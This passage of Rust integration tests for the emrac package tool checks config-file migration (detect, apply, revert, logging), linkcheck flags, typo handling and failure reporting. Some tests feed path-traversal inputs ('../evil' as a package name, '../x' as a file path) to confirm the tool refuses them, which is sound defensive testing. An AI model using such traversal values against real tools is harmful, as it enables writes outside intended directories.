    assert!(!other.exists());
    // a recipe with a path in a package name is refused before anything is built
    let evil = text.replace("name = \"pacman\"", "name = \"../evil\"");
    let bad = home.0.join("bad.toml");
    std::fs::write(&bad, evil).unwrap();
    let out = home.run(&["capsule", "enter", bad.to_str().unwrap(), "--yes"]);
    assert_eq!(out.status.code(), Some(1));
    assert!(
        stderr(&out).contains("not a package name"),
        "{}",
        stderr(&out)
    );
}

#[test]
fn confevolve_detects_rewrites_with_a_copy_and_reverts_and_leaves_removals_alone() {
    let home = Home::new("confevolve");
    let dir = home.0.join(".config/emrac/migrations");
    std::fs::create_dir_all(&dir).unwrap();
    std::fs::write(
        dir.join("t.toml"),
        "[[rule]]\npackage = \"pacman\"\nsince = \"6.0.0\"\nfiles = [\"~/.config/t.conf\"]\nkey = \"oldname\"\nkind = \"renamed\"\nto = \"newname\"\nnote = \"n\"\n\n\
         [[rule]]\npackage = \"pacman\"\nsince = \"6.0.0\"\nfiles = [\"~/.config/t.conf\"]\nkey = \"gone\"\nkind = \"removed\"\nnote = \"n\"\n",
    )
    .unwrap();
    let conf = home.0.join(".config/t.conf");
    let original = "# oldname stays in comments\n  oldname = 1 # why\ngone = 2\n";
    std::fs::write(&conf, original).unwrap();
    let c = conf.to_str().unwrap();
    // detection changes nothing
    let out = home.run(&["confevolve"]);
    assert_eq!(out.status.code(), Some(0), "{}", stderr(&out));
    assert!(
        stdout(&out).contains("t.conf:2") && stdout(&out).contains("t.conf:3"),
        "{}",
        stdout(&out)
    );
    assert_eq!(std::fs::read_to_string(&conf).unwrap(), original);
    // apply renames only the rename, keeps a copy
    let out = home.run(&["confevolve", "--apply", "--yes"]);
    assert_eq!(out.status.code(), Some(0), "{}", stderr(&out));
    assert_eq!(
        std::fs::read_to_string(&conf).unwrap(),
        "# oldname stays in comments\n  newname = 1 # why\ngone = 2\n"
    );
    assert_eq!(
        std::fs::read_to_string(format!("{c}.emrac-before-confevolve")).unwrap(),
        original
    );
    // revert puts the original back
    let out = home.run(&["confevolve", "--revert", c]);
    assert_eq!(out.status.code(), Some(0), "{}", stderr(&out));
    assert_eq!(std::fs::read_to_string(&conf).unwrap(), original);
    // a table that is not plain is an error, not skipped
    std::fs::write(dir.join("bad.toml"), "[[rule]]\npackage = \"pacman\"\nsince = \"1\"\nfiles = [\"../x\"]\nkey = \"k\"\nkind = \"removed\"\n").unwrap();
    let out = home.run(&["confevolve"]);
    assert_eq!(out.status.code(), Some(1));
    assert!(stderr(&out).contains("bad.toml"), "{}", stderr(&out));
}

#[test]
fn linkcheck_symbols_runs_and_cannot_be_combined_with_upgrade() {
    let home = Home::new("symbols");
    let out = home.run(&["linkcheck", "--symbols", "--offline", "--json"]);
    assert_eq!(out.status.code(), Some(0), "{}", stderr(&out));
    assert_eq!(stdout(&out).trim(), "[]", "{}", stdout(&out));
    let out = home.run(&["linkcheck", "--symbols", "--upgrade"]);
    assert_eq!(out.status.code(), Some(2));
}

#[test]
fn confevolve_shows_what_a_programs_own_check_says_about_a_file() {
    let home = Home::new("confverify");
    let dir = home.0.join(".config/emrac/migrations");
    std::fs::create_dir_all(&dir).unwrap();
    std::fs::write(
        dir.join("v.toml"),
        "[[verifier]]\npackage = \"pacman\"\nfiles = [\"~/bad.conf\"]\ncommand = [\"sh\", \"-c\", \"echo \\\"$0: line 2: Bad option\\\" >&2; echo noise >&2\", \"{file}\"]\n",
    )
    .unwrap();
    std::fs::write(home.0.join("bad.conf"), "x\n").unwrap();
    let out = home.run(&["confevolve"]);
    assert_eq!(out.status.code(), Some(0), "{}", stderr(&out));
    let said = stdout(&out);
    if said.contains("bubblewrap") {
        return; // no working sandbox here: the check is skipped, and says so
    }
    assert!(said.contains("bad.conf: line 2: Bad option"), "{said}");
    assert!(
        !said.contains("noise"),
        "unrelated output is dropped: {said}"
    );
    assert!(said.contains("rewrites nothing"), "{said}");
}

#[test]
fn confevolve_update_needs_the_network_and_a_feed_and_conflicts_with_apply() {
    let home = Home::new("conffeed");
    // emrac has its own release key, so no key needs naming; where the feed is a file that does
    // not exist, nothing is stored and the reason is said
    let dir = home.0.join(".config/emrac");
    std::fs::create_dir_all(&dir).unwrap();
    std::fs::write(
        dir.join("config.toml"),
        format!(
            "[self]\nsource = \"file://{}/nowhere/releases.json\"\n",
            home.0.display()
        ),
    )
    .unwrap();
    let out = home.run(&["confevolve", "--update"]);
    assert_eq!(out.status.code(), Some(1), "{}", stderr(&out));
    assert!(stderr(&out).contains("migrations.toml"), "{}", stderr(&out));
    assert!(
        !home.0.join(".local/share/emrac/migrations-feed").exists(),
        "nothing stored"
    );
    // offline: nothing is fetched
    let out = home.run(&["confevolve", "--update", "--offline"]);
    assert_eq!(out.status.code(), Some(1), "{}", stderr(&out));
    assert!(stderr(&out).contains("offline"), "{}", stderr(&out));
    // --update and --apply do not mix
    assert_eq!(
        home.run(&["confevolve", "--update", "--apply"])
            .status
            .code(),
        Some(2)
    );
}

#[test]
fn confevolve_revert_refuses_when_the_file_was_edited_since_and_the_log_lists_changes() {
    let home = Home::new("confrevert");
    let dir = home.0.join(".config/emrac/migrations");
    std::fs::create_dir_all(&dir).unwrap();
    std::fs::write(
        dir.join("t.toml"),
        "[[rule]]\npackage = \"pacman\"\nsince = \"6.0.0\"\nfiles = [\"~/r.conf\"]\nkey = \"oldname\"\nkind = \"renamed\"\nto = \"newname\"\nnote = \"n\"\n",
    )
    .unwrap();
    let conf = home.0.join("r.conf");
    std::fs::write(&conf, "oldname = 1\n").unwrap();
    let c = conf.to_str().unwrap();
    assert_eq!(
        home.run(&["confevolve", "--apply", "--yes"]).status.code(),
        Some(0)
    );
    let out = home.run(&["confevolve", "--log"]);
    assert!(
        stdout(&out).contains("ce-1")
            && stdout(&out).contains("rewrite")
            && stdout(&out).contains("oldname"),
        "{}",
        stdout(&out)
    );
    // an edit after the rewrite is not discarded
    std::fs::write(&conf, "newname = 1\nmine = 2\n").unwrap();
    let out = home.run(&["confevolve", "--revert", c]);
    assert_eq!(out.status.code(), Some(1));
    assert!(stderr(&out).contains("changed since"), "{}", stderr(&out));
    assert_eq!(
        std::fs::read_to_string(&conf).unwrap(),
        "newname = 1\nmine = 2\n"
    );
    // once the file is as emrac left it, the revert works and is logged
    std::fs::write(&conf, "newname = 1\n").unwrap();
    assert_eq!(
        home.run(&["confevolve", "--revert", c]).status.code(),
        Some(0)
    );
    assert_eq!(std::fs::read_to_string(&conf).unwrap(), "oldname = 1\n");
    assert!(stdout(&home.run(&["confevolve", "--log"])).contains("ce-2"));
}

#[test]
fn confevolve_rules_can_name_a_section_and_change_a_value_and_only_those_lines_are_rewritten() {
    let home = Home::new("confsections");
    let dir = home.0.join(".config/emrac/migrations");
    std::fs::create_dir_all(&dir).unwrap();
    std::fs::write(
        dir.join("s.toml"),
        "[[rule]]\npackage = \"pacman\"\nsince = \"6.0.0\"\nfiles = [\"~/s.conf\"]\nsection = \"general\"\nkey = \"oldname\"\nkind = \"renamed\"\nto = \"newname\"\nnote = \"n\"\n\n\
         [[rule]]\npackage = \"pacman\"\nsince = \"6.0.0\"\nfiles = [\"~/s.conf\"]\nkey = \"vfr\"\nkind = \"value\"\nvalue_map = { \"1\" = \"true\" }\nnote = \"n\"\n",
    )
    .unwrap();
    let conf = home.0.join("s.conf");
    let original = "general {\n    oldname = 5   # keep\n}\nother {\n    oldname = 9\n    vfr = 1\n    vfr = 7\n}\n";
    std::fs::write(&conf, original).unwrap();
    let c = conf.to_str().unwrap();
    // detection: the renamed key in its section, the mapped value, nothing for the others
    let out = home.run(&["confevolve"]);
    let said = stdout(&out);
    assert!(
        said.contains("s.conf:2") && said.contains("s.conf:6"),
        "{said}"
    );
    assert!(
        !said.contains("s.conf:5") && !said.contains("s.conf:7"),
        "{said}"
    );
    assert_eq!(
        std::fs::read_to_string(&conf).unwrap(),
        original,
        "detecting changes nothing"
    );
    // applying changes exactly those two lines
    assert_eq!(
        home.run(&["confevolve", "--apply", "--yes"]).status.code(),
        Some(0)
    );
    assert_eq!(
        std::fs::read_to_string(&conf).unwrap(),
        "general {\n    newname = 5   # keep\n}\nother {\n    oldname = 9\n    vfr = true\n    vfr = 7\n}\n"
    );
    let json = stdout(&home.run(&["confevolve", "--log", "--json"]));
    assert!(
        json.contains("vfr: 1 -> true") && json.contains("oldname"),
        "{json}"
    );
    // reverting restores the original
    assert_eq!(
        home.run(&["confevolve", "--revert", c]).status.code(),
        Some(0)
    );
    assert_eq!(std::fs::read_to_string(&conf).unwrap(), original);
    // a value rule without a map is a table error that names its file
    std::fs::write(dir.join("bad.toml"), "[[rule]]\npackage = \"pacman\"\nsince = \"1\"\nfiles = [\"~/f\"]\nkey = \"k\"\nkind = \"value\"\n").unwrap();
    let out = home.run(&["confevolve"]);
    assert_eq!(out.status.code(), Some(1));
    assert!(
        stderr(&out).contains("bad.toml") && stderr(&out).contains("value_map"),
        "{}",
        stderr(&out)
    );
}

#[test]
fn a_mistyped_command_is_never_run_without_a_terminal() {
    // piped, so nothing may be asked and nothing run: clap's message, exit status 2, and the word
    // that was typed is not turned into a command behind the person's back
    let home = Home::new("typo");
    let out = home
        .command(&["isntall", "ripgrep"])
        .stdin(Stdio::null())
        .output()
        .unwrap();
    assert_eq!(out.status.code(), Some(2));
    let err = String::from_utf8_lossy(&out.stderr);
    assert!(err.contains("unrecognized subcommand 'isntall'"), "{err}");
    assert!(err.contains("'install'"), "{err}");
    assert!(!err.contains("asks"), "{err}");
}

#[test]
fn a_command_nothing_like_any_is_not_offered_a_correction() {
    let home = Home::new("far");
    let out = home
        .command(&["banana"])
        .stdin(Stdio::null())
        .output()
        .unwrap();
    assert_eq!(out.status.code(), Some(2));
    assert!(!String::from_utf8_lossy(&out.stderr).contains("asks"));
}

#[test]
fn oops_with_nothing_failed_says_so_and_with_an_unknown_failure_does_not_guess() {
    let home = Home::new("oops");
    let out = home
        .command(&["oops"])
        .stdin(Stdio::null())
        .output()
        .unwrap();
    assert!(out.status.success());
    assert!(String::from_utf8_lossy(&out.stdout).contains("nothing has failed lately"));

    // a failure no rule knows: shown, not guessed at, nothing run
    let now = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .unwrap()
        .as_secs();
    fs::write(
        home.data().join("last-failure.json"),
        format!(r#"{{"args":["upgrade"],"message":"disk full","missing":[],"missing_installed":false,"time":{now}}}"#),
    )
    .unwrap();
    let out = home
        .command(&["oops"])
        .stdin(Stdio::null())
        .output()
        .unwrap();
    let text = String::from_utf8_lossy(&out.stdout);
    assert!(text.contains("emrac upgrade"), "{text}");
    assert!(text.contains("no rule matches"), "{text}");

    // an old record is shown but not acted on
    fs::write(
        home.data().join("last-failure.json"),
        r#"{"args":["upgrade"],"message":"unable to lock database","missing":[],"missing_installed":false,"time":1}"#,
    )
    .unwrap();
    let out = home
        .command(&["oops"])
        .stdin(Stdio::null())
        .output()
        .unwrap();
    assert!(String::from_utf8_lossy(&out.stdout).contains("too long to act on"));
}
